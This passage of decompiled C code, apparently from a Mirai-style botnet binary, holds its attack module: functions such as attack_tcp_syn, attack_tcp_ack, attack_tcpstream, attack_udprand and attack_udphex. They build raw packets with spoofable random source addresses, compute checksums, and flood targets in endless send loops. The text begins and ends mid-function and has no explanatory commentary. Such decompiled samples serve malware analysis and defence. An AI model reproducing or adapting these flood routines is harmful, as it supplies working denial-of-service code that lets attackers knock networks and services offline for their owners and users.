        *(int *)(puVar15 + 0x28) = iVar13;
        *(ushort *)(puVar15 + 0x2c) = uVar6 << 8 | uVar6 >> 8;
        *(ushort *)(puVar15 + 0x2e) = uVar7 << 8 | uVar7 >> 8;
        *(ushort *)(puVar15 + 0x30) =
             (ushort)((uVar17 + 8 & 0xff) << 8) | (ushort)(uVar17 + 8 >> 8) & 0xff;
        iVar13 = local_2c[0] + 1;
      }
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar10 + local_2c[0] * 4);
          iVar13 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar13 + 0x14) < 0x20) {
            uVar16 = *(uint *)(iVar13 + 0x10);
            uVar17 = rand_next();
            uVar17 = (uVar17 >> (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)) +
                     (uVar16 << 0x18 | (uVar16 >> 8 & 0xff) << 0x10 | (uVar16 >> 0x10 & 0xff) << 8 |
                     uVar16 >> 0x18);
            *(uint *)((int)__buf + 0x10) =
                 uVar17 * 0x1000000 | (uVar17 >> 8 & 0xff) << 0x10 | (uVar17 >> 0x10 & 0xff) << 8 |
                 uVar17 >> 0x18;
          }
          if (iVar18 == -1) {
            uVar14 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar14;
          }
          if ((uVar11 & 0xffff) == 0xffff) {
            sVar8 = rand_next();
            *(short *)((int)__buf + 4) = sVar8;
            *(short *)((int)__buf + 0x1c) = 999 - sVar8;
          }
          if (uVar6 == 0xffff) {
            uVar9 = rand_next();
            *(undefined2 *)((int)__buf + 0x2c) = uVar9;
          }
          if (uVar7 == 0xffff) {
            uVar9 = rand_next();
            *(undefined2 *)((int)__buf + 0x2e) = uVar9;
          }
          if (cVar5 == '\0') {
            uVar14 = rand_next();
          }
          else {
            uVar14 = *(undefined4 *)((int)__buf + 0x10);
          }
          *(undefined4 *)((int)__buf + 0x28) = uVar14;
          if (cVar4 != '\0') {
            rand_str((int)__buf + 0x34,uVar12);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar9 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar9;
          *(undefined2 *)((int)__buf + 0x22) = 0;
          uVar9 = checksum_generic((int)__buf + 0x18,0x14);
          *(undefined2 *)((int)__buf + 0x22) = uVar9;
          *(undefined2 *)((int)__buf + 0x32) = 0;
          uVar9 = checksum_tcpudp((int)__buf + 0x18,(int)__buf + 0x2c,
                                  *(undefined2 *)((int)__buf + 0x30),uVar12 + 8);
          *(undefined2 *)((int)__buf + 0x32) = uVar9;
          __addr = (sockaddr *)(param_2 + local_2c[0] * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_2c[0] * 0x18) = 2;
          sendto(__fd,__buf,uVar12 + 0x34,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_socket @ 000113f8 ----

void attack_socket(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined8 uVar1;
  ushort uVar2;
  uint uVar3;
  void *__s;
  uint uVar4;
  int *piVar5;
  long lVar6;
  ssize_t sVar7;
  int extraout_r1;
  uint *puVar8;
  int iVar9;
  uint __size;
  undefined8 uVar10;
  int local_2fb8 [4];
  undefined8 local_2fa8;
  sockaddr local_2fa0;
  int local_2f90 [32];
  uint local_2f10 [3000];
  uint uStack_30;
  
  uVar2 = attack_get_opt_int(param_3,param_4,0,0x200);
  __size = (uint)uVar2;
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  __s = malloc(__size);
  local_2fa0.sa_data._0_2_ = (ushort)((uVar3 & 0xff) << 8) | (ushort)(uVar3 >> 8) & 0xff;
  local_2fa0.sa_family = 2;
  local_2fa0.sa_data._2_4_ = *(undefined4 *)(param_2 + 0x10);
  memset(__s,0,__size);
  uVar1 = DAT_000115e0;
  iVar9 = 1000;
  puVar8 = local_2f10;
  do {
    *puVar8 = 0xffffffff;
    puVar8[1] = 0;
    iVar9 = iVar9 + -1;
    puVar8[2] = 0;
    puVar8 = puVar8 + 3;
  } while (iVar9 != 0);
  do {
    local_2fb8[1] = 4;
    local_2fb8[0] = 0;
    puVar8 = local_2f10;
    do {
      uVar3 = puVar8[1];
      if (uVar3 == 1) {
        memset(local_2f90,0,0x80);
        uVar4 = *puVar8;
        local_2fa8 = uVar1;
        uVar3 = uVar4;
        if ((int)uVar4 < 0) {
          uVar3 = uVar4 + 0x1f;
        }
        local_2f90[(int)uVar3 >> 5] = 1 << (uVar4 & 0x1f);
        local_2fb8[2] = 0;
        local_2fb8[3] = 0;
        iVar9 = __select64(uVar4 + 1,0,local_2f90,0,local_2fb8 + 2);
        if (iVar9 == 1) {
          getsockopt(uVar4,1,4,local_2fb8,(socklen_t *)(local_2fb8 + 1));
          if (local_2fb8[0] == 0) {
            puVar8[1] = 2;
          }
          else {
LAB_0001156a:
            close(uVar4);
            puVar8[1] = 0;
LAB_000114f0:
            puVar8[2] = 0;
          }
        }
        else {
          if (iVar9 == -1) {
            close(uVar4);
            puVar8[1] = 0;
            puVar8[2] = 0;
          }
          uVar3 = puVar8[2];
          uVar10 = __time64(0);
          if (-(int)((ulonglong)uVar10 >> 0x20) < (int)(uint)(uVar3 + 5 < (uint)uVar10))
          goto LAB_0001156a;
        }
      }
      else if (uVar3 == 2) {
        if (__size == 1) {
          lVar6 = rand();
          __aeabi_idivmod(lVar6,400);
          __size = extraout_r1 + 500U & 0xffff;
        }
        rand_str(__s,__size);
        uVar4 = *puVar8;
        sVar7 = send(uVar4,__s,__size,0x4000);
        if ((sVar7 == -1) && (piVar5 = __errno_location(), *piVar5 != 0xb)) goto LAB_0001156a;
      }
      else if (uVar3 == 0) {
        uVar3 = socket(2,1,0);
        *puVar8 = uVar3;
        if (uVar3 != 0xffffffff) {
          uVar4 = fcntl64(uVar3,3,0);
          fcntl64(uVar3,4,uVar4 | 0x800);
          piVar5 = __errno_location();
          *piVar5 = 0;
          iVar9 = connect(uVar3,&local_2fa0,0x10);
          if ((iVar9 != -1) || (*piVar5 != 0x73)) {
            close(uVar3);
            goto LAB_000114f0;
          }
          puVar8[1] = 1;
          uVar3 = __time64(0);
          puVar8[2] = uVar3;
        }
      }
      puVar8 = puVar8 + 3;
    } while (puVar8 != &uStack_30);
  } while( true );
}

// ---- attack_tcp_syn @ 000115e8 ----

void attack_tcp_syn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  void *pvVar14;
  uint uVar15;
  int iVar16;
  int __fd;
  int iVar17;
  uint uVar18;
  undefined4 uVar19;
  undefined1 *puVar20;
  undefined4 uVar21;
  uint uVar22;
  sockaddr *__addr;
  void *__buf;
  int iVar23;
  char local_60;
  int local_2c [2];
  
  iVar23 = DAT_00011908 + 0x115fa;
  pvVar14 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar12 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar23 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar23 + DAT_0001190c));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar17 != -1) {
      iVar17 = 0;
      while (iVar17 < (int)param_1) {
        local_2c[0] = iVar17;
        puVar20 = (undefined1 *)calloc(0x80,1);
        puVar20[1] = uVar1;
        puVar20[8] = uVar2;
        *(undefined1 **)((int)pvVar14 + iVar17 * 4) = puVar20;
        *puVar20 = 0x45;
        *(undefined2 *)(puVar20 + 2) = 0x3c00;
        *(ushort *)(puVar20 + 4) = uVar4 << 8 | uVar4 >> 8;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar20 + 6) = 0x40;
        }
        puVar20[9] = 6;
        *(int *)(puVar20 + 0xc) = iVar23;
        *(undefined4 *)(puVar20 + 0x10) = *(undefined4 *)(iVar17 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar20 + 0x14) = uVar5 << 8 | uVar5 >> 8;
        *(ushort *)(puVar20 + 0x16) = uVar6 << 8 | uVar6 >> 8;
        *(uint *)(puVar20 + 0x18) = (uVar15 & 0xff) << 8 | uVar15 >> 8 & 0xff;
        *(ushort *)(puVar20 + 0x20) =
             (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 | (uVar9 & 1) << 0xb
             | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd | *(ushort *)(puVar20 + 0x20) & 0xc00f;
        *(undefined2 *)(puVar20 + 0x28) = 0x402;
        uVar18 = rand_next();
        uVar18 = (uVar18 & 0xf) + 0x578;
        *(undefined4 *)(puVar20 + 0x2c) = DAT_00011900;
        *(ushort *)(puVar20 + 0x2a) = (ushort)((uVar18 & 0xff) << 8) | (ushort)(uVar18 >> 8);
        uVar21 = rand_next();
        uVar19 = DAT_00011904;
        *(undefined4 *)(puVar20 + 0x34) = 0;
        *(undefined4 *)(puVar20 + 0x38) = uVar19;
        *(undefined4 *)(puVar20 + 0x30) = uVar21;
        iVar17 = local_2c[0] + 1;
      }
      local_60 = (char)uVar7;
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar14 + local_2c[0] * 4);
          iVar17 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar17 + 0x14) < 0x20) {
            uVar22 = *(uint *)(iVar17 + 0x10);
            uVar18 = rand_next();
            uVar18 = (uVar18 >> (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)) +
                     (uVar22 << 0x18 | (uVar22 >> 8 & 0xff) << 0x10 | (uVar22 >> 0x10 & 0xff) << 8 |
                     uVar22 >> 0x18);
            *(uint *)((int)__buf + 0x10) =
                 uVar18 * 0x1000000 | (uVar18 >> 8 & 0xff) << 0x10 | (uVar18 >> 0x10 & 0xff) << 8 |
                 uVar18 >> 0x18;
          }
          if (iVar23 == -1) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar19;
          }
          if (uVar4 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar13;
          }
          if (uVar5 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar13;
          }
          if (uVar6 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar13;
          }
          if (uVar15 == 0xffff) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar19;
          }
          if (iVar16 == 0xffff) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar19;
          }
          if (local_60 != '\0') {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar13;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar13 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar13;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar13 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar13;
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_ack @ 00011910 ----

void attack_tcp_ack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  void *pvVar15;
  uint uVar16;
  int iVar17;
  int iVar18;
  int __fd;
  int iVar19;
  uint uVar20;
  undefined4 uVar21;
  undefined1 *puVar22;
  uint uVar23;
  sockaddr *__addr;
  void *__buf;
  uint uVar24;
  int iVar25;
  int local_2c [2];
  
  iVar25 = DAT_00011c60 + 0x11922;
  pvVar15 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1);
  iVar25 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar25 + DAT_00011c64));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar19 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar19 != -1) {
      iVar19 = 0;
      while (iVar19 < (int)param_1) {
        local_2c[0] = iVar19;
        puVar22 = (undefined1 *)calloc(0x5e6,1);
        *(undefined1 **)((int)pvVar15 + iVar19 * 4) = puVar22;
        *puVar22 = 0x45;
        *(ushort *)(puVar22 + 2) =
             (ushort)((iVar18 + 0x28U & 0xff) << 8) | (ushort)(iVar18 + 0x28U >> 8) & 0xff;
        puVar22[1] = uVar1;
        *(ushort *)(puVar22 + 4) = uVar5 << 8 | uVar5 >> 8;
        puVar22[8] = uVar2;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar22 + 6) = 0x40;
        }
        *(int *)(puVar22 + 0xc) = iVar25;
        puVar22[9] = 6;
        *(undefined4 *)(puVar22 + 0x10) = *(undefined4 *)(iVar19 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar22 + 0x14) = uVar6 << 8 | uVar6 >> 8;
        *(ushort *)(puVar22 + 0x16) = uVar7 << 8 | uVar7 >> 8;
        *(uint *)(puVar22 + 0x18) = (uVar16 & 0xff) << 8 | uVar16 >> 8 & 0xff;
        *(ushort *)(puVar22 + 0x20) =
             (uVar13 & 1) << 8 | 0x50 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd | *(ushort *)(puVar22 + 0x20) & 0xc00f;
        uVar14 = rand_next();
        *(undefined2 *)(puVar22 + 0x22) = uVar14;
        if ((uVar10 & 0xff) != 0) {
          puVar22[0x21] = puVar22[0x21] | 8;
        }
        rand_str(puVar22 + 0x28,iVar18);
        iVar19 = local_2c[0] + 1;
      }
      uVar24 = iVar18 + 0x14;
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar15 + local_2c[0] * 4);
          iVar19 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar19 + 0x14) < 0x20) {
            uVar23 = *(uint *)(iVar19 + 0x10);
            uVar20 = rand_next();
            uVar20 = (uVar20 >> (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)) +
                     (uVar23 << 0x18 | (uVar23 >> 8 & 0xff) << 0x10 | (uVar23 >> 0x10 & 0xff) << 8 |
                     uVar23 >> 0x18);
            *(uint *)((int)__buf + 0x10) =
                 uVar20 * 0x1000000 | (uVar20 >> 8 & 0xff) << 0x10 | (uVar20 >> 0x10 & 0xff) << 8 |
                 uVar20 >> 0x18;
          }
          if (iVar25 == -1) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar21;
          }
          if (uVar5 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar14;
          }
          if (uVar6 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar14;
          }
          if (uVar7 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar14;
          }
          if (uVar16 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar21;
          }
          if (iVar17 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar21;
          }
          if (cVar4 != '\0') {
            rand_str((int)__buf + 0x28,iVar18);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar14;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar14 = checksum_tcpudp(__buf,(int)__buf + 0x14,(uVar24 & 0xff) << 8 | uVar24 >> 8 & 0xff
                                   ,uVar24);
          *(undefined2 *)((int)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar18 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcpstream @ 00011c68 ----

void attack_tcpstream(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  void *pvVar15;
  uint uVar16;
  int iVar17;
  int iVar18;
  int __fd;
  int iVar19;
  uint uVar20;
  undefined4 uVar21;
  undefined1 *puVar22;
  uint uVar23;
  sockaddr *__addr;
  void *__buf;
  uint uVar24;
  int iVar25;
  int aiStack_2c [2];
  
  iVar25 = DAT_00011c60 + 0x11922;
  pvVar15 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1);
  iVar25 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar25 + DAT_00011c64));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    aiStack_2c[0] = 1;
    iVar19 = setsockopt(__fd,0,3,aiStack_2c,4);
    if (iVar19 != -1) {
      iVar19 = 0;
      while (iVar19 < (int)param_1) {
        aiStack_2c[0] = iVar19;
        puVar22 = (undefined1 *)calloc(0x5e6,1);
        *(undefined1 **)((int)pvVar15 + iVar19 * 4) = puVar22;
        *puVar22 = 0x45;
        *(ushort *)(puVar22 + 2) =
             (ushort)((iVar18 + 0x28U & 0xff) << 8) | (ushort)(iVar18 + 0x28U >> 8) & 0xff;
        puVar22[1] = uVar1;
        *(ushort *)(puVar22 + 4) = uVar5 << 8 | uVar5 >> 8;
        puVar22[8] = uVar2;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar22 + 6) = 0x40;
        }
        *(int *)(puVar22 + 0xc) = iVar25;
        puVar22[9] = 6;
        *(undefined4 *)(puVar22 + 0x10) = *(undefined4 *)(iVar19 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar22 + 0x14) = uVar6 << 8 | uVar6 >> 8;
        *(ushort *)(puVar22 + 0x16) = uVar7 << 8 | uVar7 >> 8;
        *(uint *)(puVar22 + 0x18) = (uVar16 & 0xff) << 8 | uVar16 >> 8 & 0xff;
        *(ushort *)(puVar22 + 0x20) =
             (uVar13 & 1) << 8 | 0x50 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd | *(ushort *)(puVar22 + 0x20) & 0xc00f;
        uVar14 = rand_next();
        *(undefined2 *)(puVar22 + 0x22) = uVar14;
        if ((uVar10 & 0xff) != 0) {
          puVar22[0x21] = puVar22[0x21] | 8;
        }
        rand_str(puVar22 + 0x28,iVar18);
        iVar19 = aiStack_2c[0] + 1;
      }
      uVar24 = iVar18 + 0x14;
      do {
        for (aiStack_2c[0] = 0; aiStack_2c[0] < (int)param_1; aiStack_2c[0] = aiStack_2c[0] + 1) {
          __buf = *(void **)((int)pvVar15 + aiStack_2c[0] * 4);
          iVar19 = aiStack_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar19 + 0x14) < 0x20) {
            uVar23 = *(uint *)(iVar19 + 0x10);
            uVar20 = rand_next();
            uVar20 = (uVar20 >> (uint)*(byte *)(aiStack_2c[0] * 0x18 + param_2 + 0x14)) +
                     (uVar23 << 0x18 | (uVar23 >> 8 & 0xff) << 0x10 | (uVar23 >> 0x10 & 0xff) << 8 |
                     uVar23 >> 0x18);
            *(uint *)((int)__buf + 0x10) =
                 uVar20 * 0x1000000 | (uVar20 >> 8 & 0xff) << 0x10 | (uVar20 >> 0x10 & 0xff) << 8 |
                 uVar20 >> 0x18;
          }
          if (iVar25 == -1) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar21;
          }
          if (uVar5 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar14;
          }
          if (uVar6 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar14;
          }
          if (uVar7 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar14;
          }
          if (uVar16 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar21;
          }
          if (iVar17 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar21;
          }
          if (cVar4 != '\0') {
            rand_str((int)__buf + 0x28,iVar18);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar14;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar14 = checksum_tcpudp(__buf,(int)__buf + 0x14,(uVar24 & 0xff) << 8 | uVar24 >> 8 & 0xff
                                   ,uVar24);
          *(undefined2 *)((int)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)(aiStack_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar18 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udprand @ 00011c6c ----

void attack_udprand(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  char cVar2;
  ushort uVar3;
  ushort uVar4;
  ushort uVar5;
  int *piVar6;
  uint uVar7;
  void *__buf;
  int __fd;
  uint uVar8;
  uint uVar9;
  size_t __n;
  int *piVar10;
  int iVar11;
  sockaddr local_38;
  
  piVar6 = (int *)calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x400);
  cVar2 = attack_get_opt_int(param_3,param_4,1);
  memset(&local_38,0,0x10);
  if (uVar4 == 0xffff) {
    uVar4 = rand_next();
  }
  else {
    uVar4 = uVar4 << 8 | uVar4 >> 8;
  }
  iVar11 = 0;
  while( true ) {
    if ((int)param_1 <= iVar11) {
      if (cVar2 == '\0') {
        __n = 0x32;
        __buf = (void *)(DAT_00011da4 + 0x11d9e);
      }
      else {
        __n = uVar7 & 0xffff;
        __buf = malloc(__n + 1);
        rand_str(__buf,__n);
      }
      piVar1 = piVar6;
      do {
        do {
          piVar10 = piVar1;
          piVar1 = piVar6;
        } while (piVar10 == piVar6 + param_1);
        send(*piVar10,__buf,__n,0x4000);
        piVar1 = piVar10 + 1;
      } while( true );
    }
    uVar5 = uVar3 << 8 | uVar3 >> 8;
    if (uVar3 == 0xffff) {
      uVar5 = rand_next();
    }
    *(ushort *)param_2->sa_data = uVar5;
    __fd = socket(2,2,0);
    piVar6[iVar11] = __fd;
    if (__fd == -1) break;
    local_38.sa_family = 2;
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data._0_2_ = uVar4;
    bind(__fd,&local_38,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar9._0_2_ = param_2[1].sa_family;
      uVar9._2_1_ = param_2[1].sa_data[0];
      uVar9._3_1_ = param_2[1].sa_data[1];
      uVar8 = rand_next();
      uVar8 = (uVar8 >> param_2[1].sa_data[2]) +
              (uVar9 << 0x18 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
              uVar9 >> 0x18);
      *(uint *)(param_2->sa_data + 2) =
           uVar8 * 0x1000000 | (uVar8 >> 8 & 0xff) << 0x10 | (uVar8 >> 0x10 & 0xff) << 8 |
           uVar8 >> 0x18;
    }
    iVar11 = iVar11 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_udphex @ 00011da8 ----

void attack_udphex(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  void *pvVar5;
  void *pvVar6;
  uint uVar7;
  int __fd;
  uint uVar8;
  uint uVar9;
  size_t sVar10;
  int iVar11;
  void *pvVar12;
  sockaddr local_38;
  
  pvVar5 = calloc(param_1,4);
  pvVar6 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar1 = attack_get_opt_int(param_3,param_4,1);
  memset(&local_38,0,0x10);
  if (uVar3 == 0xffff) {
    uVar3 = rand_next();
  }
  else {
    uVar3 = uVar3 << 8 | uVar3 >> 8;
  }
  iVar11 = 0;
  while( true ) {
    if ((int)param_1 <= iVar11) {
      do {
        for (sVar10 = 0; param_1 != sVar10; sVar10 = sVar10 + 1) {
          pvVar12 = *(void **)((int)pvVar5 + sVar10 * 4);
          if (cVar1 != '\0') {
            rand_str(pvVar12,uVar7 & 0xffff);
          }
          send(*(int *)((int)pvVar6 + sVar10 * 4),pvVar12,uVar7 & 0xffff,0x4000);
        }
      } while( true );
    }
    rand();
    pvVar12 = calloc(0xffff,1);
    *(void **)((int)pvVar5 + iVar11 * 4) = pvVar12;
    uVar4 = uVar2 << 8 | uVar2 >> 8;
    if (uVar2 == 0xffff) {
      uVar4 = rand_next();
    }
    *(ushort *)param_2->sa_data = uVar4;
    __fd = socket(2,2,0);
    *(int *)((int)pvVar6 + iVar11 * 4) = __fd;
    if (__fd == -1) break;
    local_38.sa_family = 2;
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data._0_2_ = uVar3;
    bind(__fd,&local_38,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar9._0_2_ = param_2[1].sa_family;
      uVar9._2_1_ = param_2[1].sa_data[0];
      uVar9._3_1_ = param_2[1].sa_data[1];
